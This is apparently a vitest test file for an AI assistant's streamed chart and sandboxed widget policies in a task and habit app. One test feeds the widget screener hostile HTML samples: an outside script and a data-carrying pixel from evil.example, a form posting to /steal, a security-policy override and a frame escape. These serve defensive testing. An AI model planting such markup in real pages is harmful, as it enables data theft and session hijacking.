import { describe, expect, it } from "vitest";
import {
  StreamedSandboxedUiSchema,
  StreamedVisualReportSchema,
  WorkspaceReadInputSchema,
  type StreamedSandboxedUi,
  type StreamedVisualReport,
  type WorkspaceReadResult,
} from "@repo/contracts";
import { describeWorkspaceAnalytics, describeWorkspaceRead } from "../domain/policies/read-narration-policy";
import { createJargonScrubTransform, findInternalJargon, scrubAssistantParts } from "../domain/policies/response-language-policy";
import {
  VISUAL_INVALID_MESSAGE,
  VISUAL_NOT_VERIFIED_MESSAGE,
  createStreamedUiTransform,
  type ExpectedUi,
  materializeStreamedUi,
  scanVisualBody,
} from "../domain/policies/streamed-ui-policy";
import { createTurnEvidence, type TurnEvidence } from "../domain/policies/turn-evidence";

type Chunk = { type: string; id?: string; delta?: string; data?: unknown };

const verified = (rates: Record<string, number> = {}): TurnEvidence => ({
  ...createTurnEvidence(), hasVerifiedRead: true, verifiedHabitRates: new Map(Object.entries(rates)),
});

/** Streams `reply` in pieces of `size` characters with a clock that advances 10 ms per piece. */
async function stream(reply: string, evidence: TurnEvidence, size = 5, scrub = true, expected: ExpectedUi = {}): Promise<Chunk[]> {
  let time = 0;
  const source = new ReadableStream<unknown>({
    start(controller) {
      controller.enqueue({ type: "start", messageId: "m" });
      controller.enqueue({ type: "text-start", id: "t1" });
      for (let index = 0; index < reply.length; index += size) controller.enqueue({ type: "text-delta", id: "t1", delta: reply.slice(index, index + size) });
      controller.enqueue({ type: "text-end", id: "t1" });
      controller.enqueue({ type: "finish", finishReason: "stop" });
      controller.close();
    },
  }).pipeThrough(createStreamedUiTransform(evidence, { expected, now: () => (time += 10) }));
  const output = scrub ? source.pipeThrough(createJargonScrubTransform()) : source;
  const chunks: Chunk[] = [];
  for await (const chunk of output as unknown as AsyncIterable<Chunk>) chunks.push(chunk);
  return chunks;
}
const prose = (chunks: readonly Chunk[]) => chunks.filter(({ type }) => type === "text-delta").map(({ delta }) => delta).join("");
const visuals = (chunks: readonly Chunk[]) => chunks.filter(({ type }) => type === "data-visual-report").map(({ data }) => data as StreamedVisualReport);
const widgets = (chunks: readonly Chunk[]) => chunks.filter(({ type }) => type === "data-sandboxed-ui").map(({ data }) => data as StreamedSandboxedUi);

const VISUAL_REPLY = `Garden has the most open work.

\`\`\`visual Open tasks by project
{"type":"kpi_strip","items":[{"label":"Open","value":"12"},{"label":"Overdue","value":"3","tone":"overdue"}]}
{"type":"bar_chart","xKey":"project","series":[{"key":"open","label":"Open tasks","tone":"collab"}],"data":[{"project":"Garden","open":7},{"project":"Launch","open":5},{"project":"Home","open":2}]}
\`\`\`

Start with **Garden**.`;

const WIDGET_REPLY = `Drag the slider to change your pace.

\`\`\`widget Pace calculator
<style>.row{display:flex;gap:8px}</style>
<label class="row">Days <input id="d" type="range" min="1" max="9" value="3"></label>
<p id="r"></p>
<script>
const left = 18; const d = document.getElementById("d");
function render(){ document.getElementById("r").textContent = (left / d.value).toFixed(1); }
d.addEventListener("input", render); render();
</script>
\`\`\`
Try a few values.`;

describe("blocks a model labelled its own way", () => {
  const both = { visual: true, widget: true };
  const relabel = (reply: string, label: string) => reply.replace(/```(?:visual|widget)[^\n]*/, `\`\`\`${label}`);

  it.each([
    ["only a title", "Task completion planner", "Task completion planner"],
    ["a language tag", "html", "Interactive view"],
    ["nothing", "", "Interactive view"],
  ])("still builds a widget opened with %s, at any piece size", async (_name, label, title) => {
    for (const size of [1, 4, 23, 5_000]) {
      const reply = relabel(WIDGET_REPLY, label);
      const chunks = await stream(reply, verified(), size, true, both);
      expect(prose(chunks), `size ${size}`).toBe("Drag the slider to change your pace.\n\nTry a few values.");
      expect(widgets(chunks).at(-1)).toMatchObject({ status: "complete", title });
      const stored = materializeStreamedUi([{ type: "tool-getTasks", state: "output-available" }, { type: "text", text: reply }], verified(), both);
      expect(stored.map(({ type }) => type)).toEqual(["tool-getTasks", "text", "data-sandboxed-ui", "text"]);
    }
  });

  it.each([["Open tasks", "Open tasks"], ["json", "Summary"], ["", "Summary"]])("still draws a visual opened with %j", async (label, title) => {
    for (const size of [1, 6, 5_000]) {
      const chunks = await stream(relabel(VISUAL_REPLY, label), verified(), size, true, both);
      expect(prose(chunks)).toBe("Garden has the most open work.\n\nStart with **Garden**.");
      expect(visuals(chunks).at(-1)).toMatchObject({ status: "complete", title });
      expect(visuals(chunks).at(-1)!.blocks).toHaveLength(2);
    }
  });

  it("applies the same gates as a labelled block", async () => {
    const chunks = await stream(relabel(WIDGET_REPLY, "Planner"), createTurnEvidence(), 9, true, both);
    expect(widgets(chunks).at(-1)).toMatchObject({ status: "blocked" });
  });

  it("leaves real code blocks alone, whole and in one passage", async () => {
    const reply = "Run this:\n\n```bash\nbun run dev\n```\n\nThen ```x``` and `y`, or:\n\n```html\n<p>hi</p>\n```\n\nDone.";
    for (const size of [1, 5, 5_000]) {
      const chunks = await stream(reply, verified(), size, false, {});
      expect(prose(chunks), `size ${size}`).toBe(reply);
      expect(widgets(chunks)).toEqual([]);
    }
    expect(materializeStreamedUi([{ type: "text", text: reply }], verified())).toEqual([{ type: "text", text: reply }]);
    const note = "```\nmeeting notes\n```\nafter";
    expect(prose(await stream(note, verified(), 2, false, both))).toBe(note);
  });
});

describe("streamed visuals", () => {
  it.each([1, 3, 17, 4_000])("draws a visual row by row and never shows raw block text (pieces of %i)", async (size) => {
    const chunks = await stream(VISUAL_REPLY, verified(), size);
    expect(prose(chunks)).toBe("Garden has the most open work.\n\nStart with **Garden**.");
    const updates = visuals(chunks);
    const last = updates.at(-1)!;
    expect(last.status).toBe("complete");
    expect(last.title).toBe("Open tasks by project");
    expect(last.blocks.map(({ type }) => type)).toEqual(["kpi_strip", "bar_chart"]);
    for (const update of updates) expect(StreamedVisualReportSchema.safeParse(update).success).toBe(true);
    expect(new Set(chunks.filter(({ type }) => type === "data-visual-report").map(({ id }) => id)).size).toBe(1);
  });

  it("grows progressively: title first, then complete values only", async () => {
    const updates = visuals(await stream(VISUAL_REPLY, verified(), 4));
    expect(updates[0]).toMatchObject({ status: "streaming", title: "Open tasks by project", blocks: [] });
    const rowCounts = updates.map(({ blocks }) => {
      const chart = blocks.find((block) => block.type === "bar_chart");
      return chart?.type === "bar_chart" ? chart.data.length : 0;
    });
    expect(rowCounts).toContain(1);
    expect(rowCounts).toContain(2);
    expect(rowCounts.at(-1)).toBe(3);
    expect([...rowCounts].sort((a, b) => a - b)).toEqual(rowCounts);
    // A half-written number must never appear: every value on screen is a final one.
    for (const { blocks } of updates) {
      for (const block of blocks) {
        if (block.type === "bar_chart") for (const row of block.data) expect([7, 5, 2]).toContain(row.open);
      }
    }
  });

  it("keeps prose on both sides as separate, well-formed text parts", async () => {
    const chunks = await stream(VISUAL_REPLY, verified());
    const order = chunks.filter(({ type }, index) => type !== chunks[index - 1]?.type).map(({ type }) => type);
    expect(order).toEqual(["start", "text-start", "text-delta", "text-end", "data-visual-report", "text-start", "text-delta", "text-end", "finish"]);
    const ids = chunks.filter(({ type }) => type === "text-start").map(({ id }) => id);
    expect(new Set(ids).size).toBe(2);
  });

  it("snaps habit rates to the values read this turn, in lists and charts", async () => {
    const reply = [
      "```visual Consistency",
      '{"type":"leaderboard","metricLabel":"Consistency","unit":"%","rows":[{"label":"Exercise","value":80,"displayValue":"80%"}]}',
      '{"type":"bar_chart","unit":"%","xKey":"habit","series":[{"key":"rate","label":"Rate"}],"data":[{"habit":"Exercise","rate":81},{"habit":"Read","rate":100}]}',
      "```",
    ].join("\n");
    const { blocks } = visuals(await stream(reply, verified({ exercise: 75.3, read: 100 }))).at(-1)!;
    expect(blocks[0]).toMatchObject({ rows: [{ label: "Exercise", value: 75.3, displayValue: "75.3%" }] });
    expect(blocks[1]).toMatchObject({ data: [{ habit: "Exercise", rate: 75.3 }, { habit: "Read", rate: 100 }] });
  });

  it("leaves out a visual whose numbers were never read, live and in storage", async () => {
    const chunks = await stream(VISUAL_REPLY, createTurnEvidence());
    expect(visuals(chunks)).toEqual([]);
    expect(prose(chunks)).toContain(VISUAL_NOT_VERIFIED_MESSAGE);
    const stored = materializeStreamedUi([{ type: "text", text: VISUAL_REPLY }, { type: "tool-getTasks", state: "output-available" }], verified());
    expect(stored.some(({ type }) => type === "data-visual-report")).toBe(false);
    expect(JSON.stringify(stored)).toContain(VISUAL_NOT_VERIFIED_MESSAGE);
  });

  it("accepts wrappers, arrays, pretty-printed blocks, and harmless shape slips", async () => {
    const wrapper = '```visual\n{"title":"Week","subtitle":"Mon to Sun","blocks":[\n  {"type":"kpi_strip","items":[{"label":"Done","value":5,"tone":"green"}]},\n  {"type":"leaderboard","metricLabel":"Tasks","rows":[{"label":"Garden","value":"12"},{"label":"Home","value":3}]}\n]}\n```';
    const report = visuals(await stream(wrapper, verified())).at(-1)!;
    expect(report).toMatchObject({ title: "Week", subtitle: "Mon to Sun", status: "complete" });
    expect(report.blocks[0]).toMatchObject({ items: [{ label: "Done", value: "5", tone: "neutral" }] });
    expect(report.blocks[1]).toMatchObject({ rows: [{ value: 12, max: 12 }, { value: 3, max: 12 }] });
    const array = visuals(await stream('```visual Two\n[{"type":"callout","body":"One"},{"type":"callout","body":"Two"}]\n```', verified())).at(-1)!;
    expect(array.blocks).toHaveLength(2);
  });

  it("says so when a block is unusable instead of leaving a broken chart", async () => {
    const report = visuals(await stream('```visual Broken\n{"type":"bar_chart","data":[]}\n```\nDone.', verified())).at(-1)!;
    expect(report.status).toBe("complete");
    expect(report.blocks).toEqual([{ type: "callout", tone: "reminder", body: VISUAL_INVALID_MESSAGE }]);
  });

  it("finishes a visual that the model cut short with what is complete", async () => {
    const cut = VISUAL_REPLY.slice(0, VISUAL_REPLY.indexOf('{"project":"Launch"'));
    const report = visuals(await stream(cut, verified())).at(-1)!;
    expect(report.status).toBe("complete");
    expect(report.blocks.map(({ type }) => type)).toEqual(["kpi_strip"]);
  });

  it("leaves ordinary code and inline backticks alone", async () => {
    const reply = "Use `Run` then:\n```\nvisual inspection\n```\nor ``x`` and ```js\n1\n```";
    const chunks = await stream(reply, verified(), 1);
    expect(prose(chunks)).toBe(reply);
    expect(chunks.some(({ type }) => type.startsWith("data-"))).toBe(false);
  });

  it("ignores braces and brackets inside strings while scanning", () => {
    const scan = scanVisualBody('{"type":"callout","body":"a } b ] \\" { c"}\n{"type":"leaderboard","rows":[{"label":"x{","value":1},{"label":"y');
    expect(scan.complete).toHaveLength(1);
    expect(scan.partial).toMatchObject({ type: "leaderboard", rows: [{ label: "x{", value: 1 }] });
  });
});

describe("streamed widgets", () => {
  it("previews markup and styles, and sends scripts only with the finished, screened widget", async () => {
    const chunks = await stream(WIDGET_REPLY, verified(), 6);
    const updates = widgets(chunks);
    expect(updates.length).toBeGreaterThan(2);
    for (const update of updates) expect(StreamedSandboxedUiSchema.safeParse(update).success).toBe(true);
    for (const update of updates.slice(0, -1)) {
      expect(update.status).toBe("streaming");
      expect(JSON.stringify(update)).not.toContain("addEventListener");
      expect(JSON.stringify(update)).not.toMatch(/<[a-z]+[^>]*$/i);
    }
    const last = updates.at(-1)!;
    expect(last).toMatchObject({ status: "complete", title: "Pace calculator" });
    if (last.status !== "complete") throw new Error("unreachable");
    expect(last.css).toBe(".row{display:flex;gap:8px}");
    expect(last.html).toContain('id="d"');
    expect(last.html).not.toContain("<script");
    expect(last.jsFunctions).toContain('d.addEventListener("input", render)');
    expect(prose(chunks)).toBe("Drag the slider to change your pace.\n\nTry a few values.");
  });

  it.each([
    ["network", "<p>x</p><script>fetch('/api/agent/threads')</script>", /make network requests/],
    ["outside script", '<script src="https://evil.example/x.js"></script>', /load outside scripts/],
    ["pixel", '<img src="https://evil.example/p.gif?d=1">', /reach outside websites/],
    ["form", '<form action="/steal"><input></form>', /submit forms/],
    ["policy override", '<meta http-equiv="Content-Security-Policy" content="default-src *">', /change page security headers/],
    ["frame escape", "<script>window.top.location = '/logout'</script>", /navigate|reach outside its sandbox/],
  ])("refuses a widget that tries: %s", async (_name, body, reason) => {
    const updates = widgets(await stream(`\`\`\`widget Bad\n${body}\n\`\`\``, verified(), 7));
    const last = updates.at(-1)!;
    expect(last.status).toBe("blocked");
    expect(last.status === "blocked" && last.message).toMatch(reason);
    expect(JSON.stringify(updates)).not.toMatch(/evil\.example|fetch\(|\/steal|\/logout/);
  });

  it("needs a workspace read first and is off after outside content", async () => {
    const unread = widgets(await stream(WIDGET_REPLY, createTurnEvidence())).at(-1)!;
    expect(unread).toMatchObject({ status: "blocked", message: expect.stringMatching(/hadn't read/) });
    const outside = widgets(await stream(WIDGET_REPLY, { ...verified(), hasUntrustedContent: true })).at(-1)!;
    expect(outside).toMatchObject({ status: "blocked", message: expect.stringMatching(/shared or outside content/) });
  });

  it("does not run a widget that was cut off", async () => {
    const cut = WIDGET_REPLY.slice(0, WIDGET_REPLY.indexOf("d.addEventListener"));
    expect(widgets(await stream(cut, verified())).at(-1)).toMatchObject({ status: "blocked", message: expect.stringMatching(/cut off/) });
  });

  it("accepts a full HTML document by keeping only its content", async () => {
    const page = '```widget Page\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><style>p{margin:0}</style></head><body><p>Hi</p><script>1</script></body></html>\n```';
    expect(widgets(await stream(page, verified())).at(-1)).toMatchObject({ status: "complete", html: "<p>Hi</p>", css: "p{margin:0}", jsFunctions: "1" });
  });
});

describe("storage matches the live stream", () => {
  it.each([["visual", VISUAL_REPLY], ["widget", WIDGET_REPLY]])("%s", async (_name, reply) => {
    const live = await stream(reply, verified());
    const stored = scrubAssistantParts(materializeStreamedUi([{ type: "tool-getTasks", state: "output-available" }, { type: "text", text: reply }], verified()));
    const lastLive = live.filter(({ type }) => type.startsWith("data-")).at(-1)!;
    expect(stored.find(({ type }) => String(type).startsWith("data-"))).toEqual({ type: lastLive.type, data: lastLive.data });
    expect(stored.filter(({ type }) => type === "text").map(({ text }) => text).join("")).toBe(prose(live));
    expect(JSON.stringify(stored)).not.toContain("```");
  });
});

describe("text streaming latency", () => {
  it("releases ordinary prose a few words behind the model instead of a sentence at a time", async () => {
    const sentence = "Your reading habit has been the steadiest of all this month because you logged it on nearly every scheduled morning before work";
    const writer = createJargonScrubTransform();
    const input = writer.writable.getWriter();
    const output = writer.readable.getReader();
    let received = "";
    const reading = (async () => {
      for (;;) {
        const { value, done } = await output.read();
        if (done) return;
        received += (value as Chunk).delta ?? "";
      }
    })();
    for (const word of sentence.split(/(?<= )/)) await input.write({ type: "text-delta", id: "t", delta: word });
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(received.length).toBeGreaterThan(sentence.length - 64);
    expect(sentence.startsWith(received)).toBe(true);
    await input.close();
    await reading;
    expect(received).toBe(sentence);
  });

  it.each([
    "All of your reading this month looks really good to me, though I don't have a delete tool loaded for that.",
    "You finished most of what you planned for the week and, based on the tools available to me, three tasks remain open.",
    "Here is a long opening clause that streams right away, and then I will call the readWorkspace function to check.",
  ])("still catches plumbing language late in a sentence: %s", async (text) => {
    for (const size of [1, 4, 11]) {
      const chunks = await stream(text, createTurnEvidence(), size);
      expect(findInternalJargon(prose(chunks)), prose(chunks)).toEqual([]);
    }
  });
});

describe("written answers for instant reads", () => {
  const read = (patch: Partial<WorkspaceReadResult>, query: Record<string, unknown> = {}): WorkspaceReadResult => ({
    kind: "workspace.read", mode: "list", scopeLabel: "Your workspace", timezone: "UTC",
    query: WorkspaceReadInputSchema.parse({ entities: ["tasks"], ...query }),
    sections: [{ entity: "tasks", total: 4, rows: [], groups: [], hasMore: false }],
    ...patch,
  });

  it("states exact totals in plain words", () => {
    expect(describeWorkspaceRead(read({}, { status: "open", schedule: "today" }))).toBe("I found **4** open tasks due today.");
    expect(describeWorkspaceRead(read({ sections: [{ entity: "tasks", total: 1, rows: [], groups: [], hasMore: false }] }, { schedule: "overdue" }))).toBe("I found **1** overdue task.");
    expect(describeWorkspaceRead(read({ sections: [{ entity: "notes", total: 0, rows: [], groups: [], hasMore: false }] }))).toBe("I found no notes.");
    expect(describeWorkspaceRead(read({
      sections: [
        { entity: "projects", total: 2, rows: [], groups: [], hasMore: false },
        { entity: "tasks", total: 1_204, rows: [], groups: [], hasMore: false },
        { entity: "notes", total: 1, rows: [], groups: [], hasMore: false },
      ],
    }))).toBe("I found **2** projects, **1,204** tasks, and **1** note.");
  });

  it("summarizes metrics without inventing anything", () => {
    const base = { kind: "workspace.analytics" as const, scopeLabel: "Your workspace", description: "d", timezone: "UTC" };
    expect(describeWorkspaceAnalytics({ ...base, title: "Tasks by status", completionRatePercent: 25, points: [{ id: "open", label: "Open", value: 3 }, { id: "done", label: "Completed", value: 1 }] }))
      .toBe("**4** in total. The largest group is **Open** with 3. Completion is at **25%**.");
    expect(describeWorkspaceAnalytics({ ...base, title: "Habit check-ins", points: [{ id: "done", label: "Done", value: 0 }] })).toBe("**Habit check-ins:** nothing recorded here yet.");
  });
});
